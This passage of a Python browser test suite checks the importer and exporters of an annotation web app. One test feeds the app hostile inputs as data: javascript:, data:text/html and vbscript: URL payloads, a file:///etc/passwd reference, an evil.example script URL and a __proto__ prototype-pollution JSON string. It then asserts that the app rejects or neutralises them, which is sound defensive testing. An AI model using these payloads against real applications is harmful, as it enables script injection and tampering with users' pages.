"""Tier 5 White-Box Adversarial HTML/JS/CSS/Browser/Exporter Tests (`T5-UI-01`..`T5-UI-11`).

Covers all 11 white-box browser, security, exporter, CSS Color 4, sandbox,
and validator self-hardening specifications from Challenger 2 §4.

CRITICAL INVARIANTS:
- Resolves live deliverables strictly via `TargetPaths.from_env()` (ZERO silent fallback).
- Strictly isolated from synthetic test fixtures (live workspace targets only).
- Reuses shared `BrowserPool`, closes contexts/HTTP servers cleanly in `finally:`.
- Zero test skips and zero raw timeout sleeps.
- Every test loads live deliverables from `self.paths` so empty target roots fail loudly.
"""

from __future__ import annotations

import copy
import html
import json
import os
import shutil
import subprocess
import sys
import tempfile
import threading
import unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any

_E2E_DIR = Path(__file__).resolve().parent.parent
if str(_E2E_DIR) not in sys.path:
    sys.path.insert(0, str(_E2E_DIR))

from helpers.browser_harness import (  # noqa: E402
    BrowserPool,
    ErrorTrap,
    _parse_rgba,
    build_custom_v1_payload,
    close_export,
    extract_visible_paragraph_texts,
    file_url,
    get_case_count,
    isolated_page,
    load_in_sandboxed_iframe,
    measure_element_contrast,
    open_export,
    select_case,
    switch_tab,
    wait_for_app_ready,
    wait_for_theme,
)
from helpers.canvas_validator import validate_json_canvas_1_0  # noqa: E402
from helpers.html_static import (  # noqa: E402
    check_inline_js_node,
    check_template_demo_engine_parity,
    check_zero_cdn_static,
    parse_embedded_dialectica_data,
    parse_html_artifact,
)
from helpers.markdown_validator import validate_obsidian_markdown  # noqa: E402
from helpers.paths import (  # noqa: E402
    FOUR_EPISTEMIC_TAGS,
    TargetPaths,
    read_utf8_no_bom,
    validate_physical_mirror,
)
from helpers.yaml_validator import (  # noqa: E402
    StrictYamlError,
    _is_cm_fence_close,
    _parse_cm_fence_open,
    extract_frontmatter,
    extract_h2_sections,
    validate_wiki_frontmatter,
)


def _mkdtemp_700(prefix: str = "teamwork_t5_") -> Path:
    d = Path(tempfile.mkdtemp(prefix=prefix))
    os.chmod(d, 0o700)
    return d


def _flush_raf(page_or_frame: Any) -> None:
    page_or_frame.evaluate(
        "() => new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)))"
    )


def _studio_import_json(root: Any, raw_text: str) -> None:
    switch_tab(root, "tab-studio")
    root.locator('[data-testid="studio-json-input"]').first.fill(raw_text)
    root.locator('[data-testid="studio-import-btn"]').first.click()


class TestTier5HtmlAdversarial(unittest.TestCase):
    """11 white-box adversarial HTML/JS/CSS/Browser/Exporter tests."""

    @classmethod
    def setUpClass(cls) -> None:
        cls.paths = TargetPaths.from_env()
        # Shared Chromium context for fast execution (<= 15s total across Tier 5)
        cls.browser = BrowserPool.chromium()
        cls.context = cls.browser.new_context(
            viewport={"width": 1440, "height": 900},
            permissions=["clipboard-read", "clipboard-write"],
            reduced_motion="reduce",
        )
        cls.shared_page = cls.context.new_page()
        cls.shared_trap = ErrorTrap(cls.shared_page)

    @classmethod
    def tearDownClass(cls) -> None:
        if getattr(cls, "context", None) is not None:
            cls.context.close()

    def setUp(self) -> None:
        self.paths = TargetPaths.from_env()

    def _open_live_html(self, path: Path, viewport: tuple[int, int] = (1440, 900)) -> tuple[Any, ErrorTrap]:
        if not path.exists():
            raise AssertionError(f"Required HTML deliverable missing: {path}")
        page = self.shared_page
        trap = self.shared_trap
        try:
            page.evaluate("() => { try { localStorage.clear(); } catch (_) {} }")
        except Exception:
            pass
        page.set_viewport_size({"width": viewport[0], "height": viewport[1]})
        trap.reset()
        page.goto(file_url(path), wait_until="load")
        wait_for_app_ready(page)
        return page, trap

    def test_t5_ui_01_spoofed_epistemic_status_rejected_and_all_four_tags_rendered(self) -> None:
        """T5-UI-01 & T5-UI-10: Reject spoofed statuses, trim U+0085, render all 4 epistemic tags with WCAG AA."""
        page, trap = self._open_live_html(self.paths.demo_html)
        orig_count = get_case_count(page)

        # (1) Spoofed/invalid sources[].status MUST be rejected with visible studio-error & state preserved
        for bad_status in ("FAKE-TAG", "<script>x</script>", 123):
            bad_payload = build_custom_v1_payload(
                case_id="spoof-status",
                annotations=[
                    {
                        "id": "a1",
                        "lens": 1,
                        "paragraphId": "p1",
                        "quote": "透明指标",
                        "summary": "测试伪造标签拒绝",
                        "sources": [{"author": "A", "work": "W", "year": "2026", "status": bad_status}],
                    }
                ],
            )
            _studio_import_json(page, json.dumps(bad_payload, ensure_ascii=False))
            err = page.locator('[data-testid="studio-error"]').first
            err.wait_for(state="visible")
            self.assertIn("status", err.inner_text())
            self.assertEqual(get_case_count(page), orig_count)

        # (2) Empty/NEL/None status falls back to MEMORY-CONCEPTUAL; whitespace/NEL author/work/note/moves trimmed
        norm_payload = build_custom_v1_payload(
            case_id="nel-trim-case",
            annotations=[
                {
                    "id": "a1",
                    "lens": 1,
                    "paragraphId": "p1",
                    "quote": "透明指标",
                    "summary": "验证四级标签与空白修剪",
                    "sources": [
                        {"author": "   ", "work": "\u0085", "year": " 2026\u0085", "status": "", "note": "\u0085"},
                        {"author": "\u0085Auth2\u0085", "work": "Work2", "year": "2026", "status": "\u0085", "note": "n2"},
                        {"author": "Auth3", "work": "Work3", "year": "2026", "status": None, "note": "n3"},
                        {"author": "Auth4", "work": "Work4", "year": "2026", "status": "VERIFIED-QUOTE", "note": "n4"},
                        {"author": "Auth5", "work": "Work5", "year": "2026", "status": "VERIFIED-PARAPHRASE", "note": "n5"},
                        {"author": "Auth6", "work": "Work6", "year": "2026", "status": "WORKING-ANALOGY", "note": "n6"},
                    ],
                }
            ],
        )
        norm_payload["cases"][0]["electricMonks"]["monkA"]["steelmanMoves"] = ["\u0085推演甲1\u0085"]
        norm_payload["cases"][0]["electricMonks"]["monkA"]["acceptedCosts"] = ["\u0085代价甲1\u0085"]

        _studio_import_json(page, json.dumps(norm_payload, ensure_ascii=False))
        switch_tab(page, "tab-studio")
        self.assertEqual(page.locator('[data-testid="studio-error"]').first.inner_text().strip(), "")

        # Verify Copy-JSON contains zero \u0085 and exact normalized values
        page.locator('[data-testid="studio-copy-json-btn"]').first.click()
        copied_str = page.locator('[data-testid="studio-json-input"]').first.input_value()
        copied = json.loads(copied_str)
        self.assertNotIn("\u0085", copied_str)
        norm_srcs = copied["cases"][0]["annotations"][0]["sources"]
        self.assertEqual(norm_srcs[0]["author"], "未署名作者")
        self.assertEqual(norm_srcs[0]["work"], "")
        self.assertEqual(norm_srcs[0]["year"], "2026")
        self.assertEqual(norm_srcs[0]["status"], "MEMORY-CONCEPTUAL")
        self.assertEqual(norm_srcs[0]["note"], "")
        self.assertEqual(norm_srcs[1]["author"], "Auth2")
        self.assertEqual(norm_srcs[1]["status"], "MEMORY-CONCEPTUAL")
        self.assertEqual(norm_srcs[2]["status"], "MEMORY-CONCEPTUAL")
        self.assertEqual(copied["cases"][0]["electricMonks"]["monkA"]["steelmanMoves"], ["推演甲1"])
        self.assertEqual(copied["cases"][0]["electricMonks"]["monkA"]["acceptedCosts"], ["代价甲1"])

        # Export Canvas must also contain zero raw \u0085
        cv = open_export(page, "canvas")
        self.assertNotIn("\u0085", cv)
        close_export(page)

        # (3) All 4 epistemic tags rendered verbatim in live Inspector with WCAG AA >= 4.5 in Light & Dark
        switch_tab(page, "tab-lens")
        page.locator('[data-testid="source-passage"] mark.dl-span').first.click()
        pills = page.locator('[data-testid="inspector-panel"] .dl-status-pill')
        pill_texts = [t.strip() for t in pills.all_inner_texts()]
        for tag in FOUR_EPISTEMIC_TAGS:
            self.assertIn(f"[{tag}]", pill_texts, f"Missing live Inspector status pill [{tag}] in {pill_texts}")

        for theme in ("light", "dark"):
            cur = page.locator(".dl-app").first.get_attribute("data-theme")
            if cur != theme:
                page.locator('[data-testid="theme-toggle"]').first.click()
                wait_for_theme(page, theme)
            ratio = measure_element_contrast(page, '[data-testid="inspector-panel"] .dl-status-pill')
            self.assertGreaterEqual(ratio, 4.5, f"Status pill contrast in {theme} {ratio:.2f} < 4.5")

        trap.assert_clean()

    def test_t5_ui_02_studio_importer_offsets_prototype_pollution_and_10_url_schemes(self) -> None:
        """T5-UI-01 & T5-UI-06: Inverted/zero-width offsets, type confusion, __proto__, and 10 hostile URL schemes."""
        page, trap = self._open_live_html(self.paths.demo_html)
        orig_count = get_case_count(page)

        # (1) Inverted & zero-width offsets rejected
        for s_off, e_off in ((30, 5), (10, 10)):
            bad = build_custom_v1_payload(
                case_id=f"inv-{s_off}-{e_off}",
                annotations=[
                    {
                        "id": "a1",
                        "lens": 1,
                        "paragraphId": "p1",
                        "quote": "透明指标",
                        "startOffset": s_off,
                        "endOffset": e_off,
                        "summary": "倒置或零宽偏移量必须拒绝",
                    }
                ],
            )
            _studio_import_json(page, json.dumps(bad, ensure_ascii=False))
            err = page.locator('[data-testid="studio-error"]').first
            err.wait_for(state="visible")
            self.assertIn("endOffset", err.inner_text())
            self.assertEqual(get_case_count(page), orig_count)

        # (2) Invalid lens & non-array type-confusion payloads rejected
        bad_type_payloads = [
            build_custom_v1_payload(case_id="bad-l0", annotations=[{"id": "a1", "lens": 0, "paragraphId": "p1", "quote": "透明指标", "summary": "s"}]),
            build_custom_v1_payload(case_id="bad-l6", annotations=[{"id": "a1", "lens": 6, "paragraphId": "p1", "quote": "透明指标", "summary": "s"}]),
            build_custom_v1_payload(case_id="bad-lf", annotations=[{"id": "a1", "lens": 1.5, "paragraphId": "p1", "quote": "透明指标", "summary": "s"}]),
            build_custom_v1_payload(case_id="bad-ls", annotations=[{"id": "a1", "lens": "1", "paragraphId": "p1", "quote": "透明指标", "summary": "s"}]),
            build_custom_v1_payload(case_id="bad-lb", annotations=[{"id": "a1", "lens": True, "paragraphId": "p1", "quote": "透明指标", "summary": "s"}]),
            build_custom_v1_payload(case_id="bad-ln", annotations=[{"id": "a1", "lens": None, "paragraphId": "p1", "quote": "透明指标", "summary": "s"}]),
            {"schemaVersion": "dialectica-lens/v1", "cases": [{"id": "bp", "title": "T", "sourcePassage": {"paragraphs": "str"}, "annotations": []}]},
            {"schemaVersion": "dialectica-lens/v1", "cases": [{"id": "ba", "title": "T", "sourcePassage": {"paragraphs": [{"id": "p1", "text": "x"}]}, "annotations": {}}]},
            {"schemaVersion": "dialectica-lens/v1", "cases": [{"id": "bm", "title": "T", "sourcePassage": {"paragraphs": [{"id": "p1", "text": "x"}]}, "annotations": [], "tensionMap": []}]},
        ]
        for bp in bad_type_payloads:
            _studio_import_json(page, json.dumps(bp, ensure_ascii=False))
            page.locator('[data-testid="studio-error"]').first.wait_for(state="visible")
            self.assertTrue(page.locator('[data-testid="studio-error"]').first.inner_text().strip())
            self.assertEqual(get_case_count(page), orig_count)

        # (3) Mismatched startOffset < endOffset still recovers via quote indexOf + __proto__ + 10 hostile URLs
        hostile_urls = [
            "javascript:alert(1)",
            "JAVASCRIPT:alert(1)",
            "\tjavascript:alert(1)",
            "java\nscript:alert(1)",
            "data:text/html,<script>window.__xss=1</script>",
            "vbscript:msgbox(1)",
            "file:///etc/passwd",
            "//evil.example/x.js",
            "/relative/path",
            "blob:https://example.com/uuid",
        ]
        sources = [
            {"author": f"H{i}", "work": f"BadURL{i}", "year": "2026", "status": "MEMORY-CONCEPTUAL", "url": u}
            for i, u in enumerate(hostile_urls)
        ]
        sources.append(
            {
                "author": "SEP",
                "work": "Lacan Entry",
                "year": "2026",
                "status": "VERIFIED-PARAPHRASE",
                "url": "https://plato.stanford.edu/entries/lacan/",
            }
        )
        valid_adv = build_custom_v1_payload(
            case_id="adv-url-proto",
            annotations=[
                {
                    "id": "a1",
                    "lens": 1,
                    "paragraphId": "p1",
                    "quote": "透明指标",
                    "startOffset": 0,
                    "endOffset": 3,  # mismatched slice, but startOffset < endOffset -> must recover via indexOf
                    "summary": "错位偏移恢复 + URL 过滤 + 原型污染免疫",
                    "sources": sources,
                }
            ],
        )
        # Inject __proto__ & constructor keys directly into serialized JSON text
        raw_json = json.dumps(valid_adv, ensure_ascii=False)
        proto_raw = (
            '{"__proto__":{"polluted":true},"constructor":{"prototype":{"polluted2":true}},'
            + raw_json[1:]
        )
        _studio_import_json(page, proto_raw)
        self.assertEqual(page.locator('[data-testid="studio-error"]').first.inner_text().strip(), "")

        self.assertTrue(
            page.evaluate("() => ({}).polluted === undefined && ({}).polluted2 === undefined && window.__xss === undefined")
        )

        switch_tab(page, "tab-lens")
        span = page.locator('[data-testid="source-passage"] mark.dl-span').first
        span.wait_for(state="visible")
        self.assertEqual(span.evaluate("(e) => { const c = e.cloneNode(true); c.querySelectorAll('[aria-hidden=\"true\"]').forEach(n=>n.remove()); return c.textContent; }"), "透明指标")
        span.click()

        links = page.locator('[data-testid="inspector-panel"] a')
        self.assertEqual(links.count(), 1, "Expected ONLY the single safe https:// link to render as <a>")
        self.assertEqual(links.first.get_attribute("href"), "https://plato.stanford.edu/entries/lacan/")
        rel_val = links.first.get_attribute("rel") or ""
        self.assertIn("noopener", rel_val)
        self.assertIn("noreferrer", rel_val)
        trap.assert_clean()

    def test_t5_ui_03_hostile_wiki_md_exporter_numeric_tags_tables_triple_dash_and_controls(self) -> None:
        """T5-UI-02 & T5-UI-08: Hostile Wiki .md export passes validate_obsidian_markdown, PyYAML & yq."""
        page, trap = self._open_live_html(self.paths.template_html)

        hostile_tags = [
            "2026", "#123", "010", "1_000", "1e-5", "0x1a", "0b101", "0o77",
            "2026-11-28", "2026-11-28T12:00:00Z", "yes", "no", "on", "off",
            "YES", "NO", "ON", "OFF", "y", "n", "Y", "N", "true", "false",
            "TRUE", "FALSE", "null", "NULL", "~", ".inf", "-.inf", "+.inf",
            ".nan", "NaN", "inf", "000000", "999999", "+42", "-3.14", ".5",
            "1.2e+3", "00", "0123", "123_456", "१२३", "①②③", "[flow]",
            "{map}", "&anchor", "*alias", "!tag", "---", "dialectica",
            "valid-tag", "nested/topic",
        ]
        self.assertEqual(len(hostile_tags), 55)

        hostile_case = build_custom_v1_payload(
            case_id="hostile-wiki-export",
            title="A --- B 报告 #2026 \x08\x0c 测试",
            subtitle="副标题含 #12345 与 (#999)",
            paragraphs=[
                {
                    "id": "p1",
                    "text": (
                        "正文含数字标签 #2026、#12345 与 (#999)，以及多行 GFM 表格：\n"
                        "| 概念 | 链接 |\n"
                        "| --- | --- |\n"
                        "| 测试 | [[Page|Alias]] |\n"
                        "以及合法颜色 #B5432A 与行内代码 `#2026`。"
                    ),
                }
            ],
            annotations=[
                {
                    "id": "a1",
                    "lens": 1,
                    "paragraphId": "p1",
                    "quote": "正文含数字标签 #2026",
                    "title": "标题含 #2026 与 ---",
                    "summary": "摘要含 #12345 与 (#999) 控制符\x08\x0c",
                    "deepCut": "深切含 #202611",
                    "promptQuestion": "追问含 #999？",
                    "conceptTags": ["浮动能指"],
                    "sources": [
                        {
                            "author": "Author #2026",
                            "work": "Work #12345 --- Part 2",
                            "year": "2026",
                            "status": "MEMORY-CONCEPTUAL",
                            "note": "注记含 (#999)",
                        }
                    ],
                }
            ],
            tension_map={
                "nodes": [
                    {"id": "n1", "label": "节点一 [[A|B]] #2026", "category": "signifier", "lens": 1, "detail": "d1", "x": 150, "y": 150},
                    {"id": "n2", "label": "节点二", "category": "mediator", "lens": 2, "detail": "d2", "x": 450, "y": 150},
                ],
                "edges": [
                    {"id": "e1", "from": "n1", "to": "n2", "relation": "正常边", "polarity": "mediates"},
                    {"id": "e_self", "from": "n1", "to": "n1", "relation": "SELF_LOOP_MUST_BE_FILTERED", "polarity": "tension"},
                ],
            },
        )
        hostile_case["cases"][0]["wikiMeta"]["tags"] = hostile_tags
        hostile_case["cases"][0]["createdAt"] = "2099-12-31"
        hostile_case["cases"][0]["sourcePassage"]["paragraphs"].extend(
            [
                {
                    "id": "p2",
                    "text": (
                        "测试 ` 未闭合 #2026 以及 ``code`` 结束，路径 \\\\#2026 测试：\n"
                        "| 字段 | 值 |\n"
                        "| --- | --- |\n"
                        "| ` 未闭合 [[Page|Alias]] | ``code`` |"
                    ),
                },
                {
                    "id": "p3",
                    "text": "```python\nx = #2026\n```\n段落后文 #2027",
                },
                {
                    "id": "p4",
                    "text": "未闭合围栏前导：\n```python\ny = #2026",
                },
                {
                    "id": "p5",
                    "text": (
                        "围栏后继段落 #2027 与表格：\n"
                        "| A | B |\n"
                        "| --- | --- |\n"
                        "| [[Page|Alias]] | #9999 |"
                    ),
                },
                # T5-UI-R3-01: CommonMark §4.5 inline 3-backtick code spans & 4-space indented code blocks
                {
                    "id": "p6",
                    "text": "```inline``` 讨论 #2026 年的算法中介。",
                },
                {
                    "id": "p7",
                    "text": "```inline```\n第二行 #2027 讨论。",
                },
                {
                    "id": "p8",
                    "text": "代码示例：\n    ```python\n    x = 1",
                },
            ]
        )

        _studio_import_json(page, json.dumps(hostile_case, ensure_ascii=False))
        self.assertEqual(page.locator('[data-testid="studio-error"]').first.inner_text().strip(), "")

        md = open_export(page, "wiki")
        close_export(page)

        # Self-loop edge must be filtered from Wiki tension-map table
        self.assertNotIn("SELF_LOOP_MUST_BE_FILTERED", md)
        self.assertIn("正常边", md)

        # Verify T5-UI-R2-02 + T5-UI-R3-01: verbatim fenced code preserved, unclosed fence closed,
        # inline 3-backtick & 4-space blocks do NOT emit orphan fences swallowing downstream ## headings!
        self.assertIn("x = #2026", md)
        self.assertNotIn("x = \\#2026", md)
        self.assertIn("段落后文 \\#2027", md)
        self.assertIn("围栏后继段落 \\#2027", md)
        self.assertIn("```inline``` 讨论 \\#2026", md)
        self.assertIn("第二行 \\#2027 讨论。", md)
        self.assertIn("[[Page\\|Alias]]", md)
        self.assertIn("\\#9999", md)
        self.assertIn("\\\\\\#2026", md)

        # Verify zero unclosed CommonMark §4.5 fences at EOF & all 5 downstream ## headings preserved outside fences
        _, md_body = extract_frontmatter(md.encode("utf-8"), reject_interior_triple_dash=False)
        in_f = False
        f_ch = ""
        f_len = 0
        for bline in md_body.splitlines():
            if not in_f:
                opened = _parse_cm_fence_open(bline)
                if opened is not None:
                    in_f = True
                    f_ch, f_len = opened
            elif _is_cm_fence_close(bline, f_ch, f_len):
                in_f = False
                f_ch = ""
                f_len = 0
        self.assertFalse(in_f, f"Exported Wiki .md left an unclosed CommonMark §4.5 fence at EOF:\n{md_body}")
        h2_titles = [h for h, _ in extract_h2_sections(md_body)]
        for req_h2 in (
            "## 五阶思辨显影 (Five-Lens Dialectical Dissection)",
            "## 张力与中介图谱摘要 (Tension & Mediation Map)",
            "## 双电子僧侣隔离对撞 (Dual Electric Monks Collision)",
            "## 问题域重构与开放提问 (Reframed Open Questions)",
            "## 关联概念与 Wiki 索引链接 (Related Concepts & Wikilinks)",
        ):
            self.assertIn(req_h2, h2_titles, f"Downstream section {req_h2!r} swallowed by fence! Found: {h2_titles}")

        # Must pass hardened validate_obsidian_markdown & validate_wiki_frontmatter(..., check_date_order=True)
        ok_md, errs_md, parsed_md = validate_obsidian_markdown(
            md, check_frontmatter=True, require_dialectica_tag=True
        )
        self.assertTrue(ok_md, f"Hostile Wiki .md failed validate_obsidian_markdown: {errs_md}\nMD:\n{md[:1600]}")
        self.assertIn("---", parsed_md["frontmatter"]["title"])

        ok_do, errs_do, fm_do = validate_wiki_frontmatter(
            md, require_dialectica_tag=True, check_date_order=True
        )
        self.assertTrue(ok_do, f"Future createdAt violated updated >= created: {errs_do}")
        self.assertEqual(str(fm_do["created"]), "2099-12-31")
        self.assertGreaterEqual(str(fm_do["updated"]), "2099-12-31")

        # Cross-check frontmatter via /usr/bin/python3 yaml.safe_load (0 non-str tags) AND /usr/bin/yq
        fm_raw, _ = extract_frontmatter(md.encode("utf-8"), reject_interior_triple_dash=False)
        py_proc = subprocess.run(
            [
                "/usr/bin/python3",
                "-c",
                "import sys, json, yaml; d = yaml.safe_load(sys.stdin.read()); "
                "bad = [repr(t) for t in d['tags'] if type(t) is not str]; "
                "print(json.dumps({'non_str_tags': bad, 'count': len(d['tags'])}))",
            ],
            input=fm_raw,
            capture_output=True,
            text=True,
            timeout=15,
            check=False,
        )
        self.assertEqual(py_proc.returncode, 0, py_proc.stderr)
        py_res = json.loads(py_proc.stdout)
        self.assertEqual(py_res["non_str_tags"], [], f"PyYAML parsed non-str tags: {py_res}")
        self.assertGreaterEqual(py_res["count"], 10)

        yq_proc = subprocess.run(
            ["/usr/bin/yq", "."],
            input=fm_raw,
            capture_output=True,
            text=True,
            timeout=15,
            check=False,
        )
        self.assertEqual(yq_proc.returncode, 0, f"/usr/bin/yq failed on hostile Wiki frontmatter: {yq_proc.stderr}")
        yq_data = json.loads(yq_proc.stdout)
        self.assertTrue(all(type(t) is str for t in yq_data["tags"]))

        # Studio Quick-Create path with unmatched single backtick before double-backtick + #999
        switch_tab(page, "tab-studio")
        page.locator('[data-testid="studio-title-input"]').first.fill("工坊反引号测试")
        page.locator('[data-testid="studio-text-input"]').first.fill(
            "测试 ` 未闭合 #999 以及 ``code`` 结束与透明指标。"
        )
        page.locator('[data-testid="studio-quote-input"]').first.fill("透明指标")
        page.locator('[data-testid="studio-lens-select"]').first.select_option("1")
        page.locator('[data-testid="studio-summary-input"]').first.fill("检查工坊快建导出转义 #999")
        page.locator('[data-testid="studio-create-btn"]').first.click()
        md_qc = open_export(page, "wiki")
        close_export(page)
        ok_qc, errs_qc, _ = validate_obsidian_markdown(
            md_qc, check_frontmatter=True, require_dialectica_tag=True
        )
        self.assertTrue(ok_qc, f"Quick-Create Wiki .md with unmatched backtick failed: {errs_qc}")
        trap.assert_clean()

    def test_t5_ui_04_hostile_canvas_exporter_literal_bs_n_linebreaks_empty_and_high_volume(self) -> None:
        """T5-UI-03 & T5-UI-09: Canvas exporter linebreaks, C:\\new\\test, \\nabla, empty & 60-ann high-volume."""
        page, trap = self._open_live_html(self.paths.template_html)

        # (1) Hostile line breaks (\r\n, \r, \u0085, \u2028, \u2029) + C:\new\test + CJK-adjacent Win paths + LaTeX (\nabla_x, \nabla方程, \nu, \ni) + inline `\n`
        p1_payload = build_custom_v1_payload(
            case_id="canvas-linebreaks",
            title="路径 C:\\new\\test 与梯度 \\nabla f = 0",
            paragraphs=[
                {
                    "id": "p1",
                    "text": (
                        "第一行\r\n第二行\r第三行\u0085第四行\u2028第五行\u2029"
                        "路径 C:\\new\\test 与路径C:\\n1\\test合法 及路径 C:\\new\\n\\test 合法，"
                        "公式 \\nabla_x f = 0、\\nabla方程、\\nu = 1、x \\ni y、"
                        "\\ncong、\\nleqslant、\\ngeqslant、\\notag、\\norm、\\normalfont、\\napprox、\\nobreak 及代码 `\\n`。"
                    ),
                }
            ],
            annotations=[
                {
                    "id": "a1",
                    "lens": 1,
                    "paragraphId": "p1",
                    "quote": "路径 C:\\new\\test",
                    "summary": "摘要含\\r与\\u0085\r\u0085及公式 \\nabla_x f = 0、\\ncong、\\nleqslant、\\normalfont 与 \\nu = 1",
                }
            ],
        )
        p1_payload["cases"][0]["electricMonks"]["monkA"]["steelmanMoves"] = [
            "步骤甲\r\n含换行\r与NEL\u0085以及LS\u2028和PS\u2029"
        ]
        _studio_import_json(page, json.dumps(p1_payload, ensure_ascii=False))
        self.assertEqual(page.locator('[data-testid="studio-error"]').first.inner_text().strip(), "")
        cv1 = open_export(page, "canvas")
        close_export(page)

        for forbidden_lb in ("\r", "\u0085", "\u2028", "\u2029"):
            self.assertNotIn(forbidden_lb, cv1, f"Raw line-break {forbidden_lb!r} leaked into exported .canvas")
        ok1, errs1, _ = validate_json_canvas_1_0(cv1, require_cjk_width=True, min_margin_px=40)
        self.assertTrue(ok1, f"Hostile line-break Canvas failed hardened validator: {errs1}")

        # (2) Minimal empty case (0 anns / 0 map nodes / null monks / 0 reframes)
        empty_case = {
            "schemaVersion": "dialectica-lens/v1",
            "activeCaseId": "minimal-empty",
            "cases": [
                {
                    "id": "minimal-empty",
                    "title": "极简空案例",
                    "sourcePassage": {"paragraphs": [{"id": "p1", "text": "仅有一段极简中文测试文本。"}]},
                    "annotations": [],
                    "tensionMap": {"nodes": [], "edges": []},
                    "electricMonks": None,
                    "reframePrompts": [],
                    "wikiMeta": {"slug": "minimal-empty", "tags": ["dialectica"], "relatedConcepts": []},
                }
            ],
        }
        _studio_import_json(page, json.dumps(empty_case, ensure_ascii=False))
        cv_empty = open_export(page, "canvas")
        close_export(page)
        ok_e, errs_e, _ = validate_json_canvas_1_0(cv_empty, require_cjk_width=True, min_margin_px=40)
        self.assertTrue(ok_e, f"Minimal empty Canvas failed: {errs_e}")

        # (3) High-volume stress case (60 annotations across 5 lenses, 2000-char CJK, 25 map nodes)
        long_cjk = ("制度中介与二阶观察张力分析测试文本。") * 125  # 2,125 CJK chars
        anns_60 = [
            {
                "id": f"hv-a-{i}",
                "lens": (i % 5) + 1,
                "paragraphId": "p1",
                "quote": "制度中介与二阶观察",
                "title": f"高密度批注 {i + 1}",
                "summary": f"批注摘要 {i + 1}：展示在高密度 60 条批注下卡片高度估算与零重叠布局的稳定性。",
            }
            for i in range(60)
        ]
        nodes_25 = [
            {
                "id": f"hv-n-{i}",
                "label": f"节点 {i + 1}",
                "category": ["signifier", "mediator", "tension", "observer", "reframe"][i % 5],
                "lens": (i % 5) + 1,
                "detail": f"详情 {i + 1}",
                "x": 120 + (i % 5) * 180,
                "y": 100 + (i // 5) * 140,
            }
            for i in range(25)
        ]
        edges_24 = [
            {"id": f"hv-e-{i}", "from": f"hv-n-{i}", "to": f"hv-n-{i + 1}", "relation": "关联", "polarity": "mediates"}
            for i in range(24)
        ]
        hv_payload = build_custom_v1_payload(
            case_id="high-volume-60",
            title="高密度 60 批注压力测试",
            paragraphs=[{"id": "p1", "text": long_cjk}],
            annotations=anns_60,
            tension_map={"nodes": nodes_25, "edges": edges_24},
        )
        _studio_import_json(page, json.dumps(hv_payload, ensure_ascii=False))
        cv_hv = open_export(page, "canvas")
        close_export(page)
        ok_hv, errs_hv, _ = validate_json_canvas_1_0(cv_hv, require_cjk_width=True, min_margin_px=40)
        self.assertTrue(ok_hv, f"High-volume 60-ann Canvas failed: {errs_hv}")

        # (4) Anti-vacuity: M18 + English/bilingual/spoofed-fence double-escaped \n payloads MUST fail loudly (T5-UI-R2-01 + T5-UI-R3-01)
        corrupt_bs_n_samples = [
            "含字面双反斜杠\\n换行的中文思辨卡片内容用于触发检测。",
            "First sentence.\\nline two starts here.",
            "Hello!\\nworld is broken",
            "Summary:\\nnext paragraph here",
            "第一段中文\\nsecond paragraph in English",
            "First item \\nsecond item",
            "First paragraph.\\nsecond paragraph.",
            "Clause A,\\nclause B",
            "Option A:\\nnext line broken",
            "Note:\\nfirst bullet",
            "```a```\nCorrupt line one\\nline two\n```",
            "```foo`bar\nCorrupt\\nline\n```",
            "Monk A:\\n核心命题\\n自承代价",
        ]
        for idx_s, sample_txt in enumerate(corrupt_bs_n_samples):
            m18_canvas = {
                "nodes": [
                    {
                        "id": f"00000000000001{idx_s:02d}",
                        "type": "text",
                        "x": 0,
                        "y": 0,
                        "width": 460,
                        "height": 200,
                        "color": "3",
                        "text": sample_txt,
                    }
                ],
                "edges": [],
            }
            ok_m18, errs_m18, _ = validate_json_canvas_1_0(json.dumps(m18_canvas, ensure_ascii=False))
            self.assertFalse(
                ok_m18,
                f"Double-escaped newline payload {sample_txt!r} escaped canvas_validator! errs={errs_m18}",
            )

        # Valid CommonMark 4-char closing fences & extended AMS/LaTeX math macros MUST pass (T5-UI-R3-01)
        for idx_ok, ok_txt in enumerate(
            (
                "```python\ns = '\\n'\n````",
                "~~~python\ns = '\\n'\n~~~~",
                "Math $a \\ncong b \\nleqslant c \\ngeqslant d$ \\notag \\norm{x} \\normalfont \\npreceq \\nsubseteqq \\nsucceq \\nsupseteqq",
            )
        ):
            valid_cv = {
                "nodes": [
                    {
                        "id": f"00000000000002{idx_ok:02d}",
                        "type": "text",
                        "x": 0,
                        "y": 0,
                        "width": 460,
                        "height": 200,
                        "color": "3",
                        "text": ok_txt,
                    }
                ],
                "edges": [],
            }
            ok_v, errs_v, _ = validate_json_canvas_1_0(json.dumps(valid_cv, ensure_ascii=False))
            self.assertTrue(ok_v, f"Valid CommonMark fence / LaTeX macro falsely rejected: {ok_txt!r} -> {errs_v}")

        # (5) T5-UI-R4-01: Live Canvas exporter CommonMark §4.5 fenced paragraphs, unclosed fences,
        # multi-line contextNote/quote/summary/monk/reframe hardening & negative-regression controls (Chromium + Firefox)
        def _scan_cm_fences(text: str) -> tuple[bool, int, list[str]]:
            in_f = False
            f_ch = ""
            f_len = 0
            fence_opens = 0
            outside_lines: list[str] = []
            for ln in text.splitlines():
                if not in_f:
                    opened = _parse_cm_fence_open(ln)
                    if opened is not None:
                        in_f = True
                        f_ch, f_len = opened
                        fence_opens += 1
                    else:
                        outside_lines.append(ln)
                elif _is_cm_fence_close(ln, f_ch, f_len):
                    in_f = False
                    f_ch = ""
                    f_len = 0
            return in_f, fence_opens, outside_lines

        p2_marker = "第二段正常中文讨论：此处应被正常渲染为正文，而不是代码！"

        def _make_r4_cases(prefix: str) -> list[tuple[str, dict[str, Any], int]]:
            c_3bt = build_custom_v1_payload(
                case_id=f"{prefix}-fenced-3bt",
                title="标准三反引号代码块导出",
                paragraphs=[
                    {"id": "p1", "text": "```python\ns = '\\n'\n```"},
                    {"id": "p2", "text": p2_marker},
                ],
                annotations=[
                    {"id": "a1", "lens": 1, "paragraphId": "p2", "quote": "第二段正常中文讨论", "summary": "验证标准反引号代码块导出。"}
                ],
            )
            c_3tilde = build_custom_v1_payload(
                case_id=f"{prefix}-fenced-3tilde",
                title="标准三波浪线代码块导出",
                paragraphs=[
                    {"id": "p1", "text": "~~~python\ns = '\\n'\n~~~"},
                    {"id": "p2", "text": p2_marker},
                ],
                annotations=[
                    {"id": "a1", "lens": 1, "paragraphId": "p2", "quote": "第二段正常中文讨论", "summary": "验证波浪线代码块导出。"}
                ],
            )
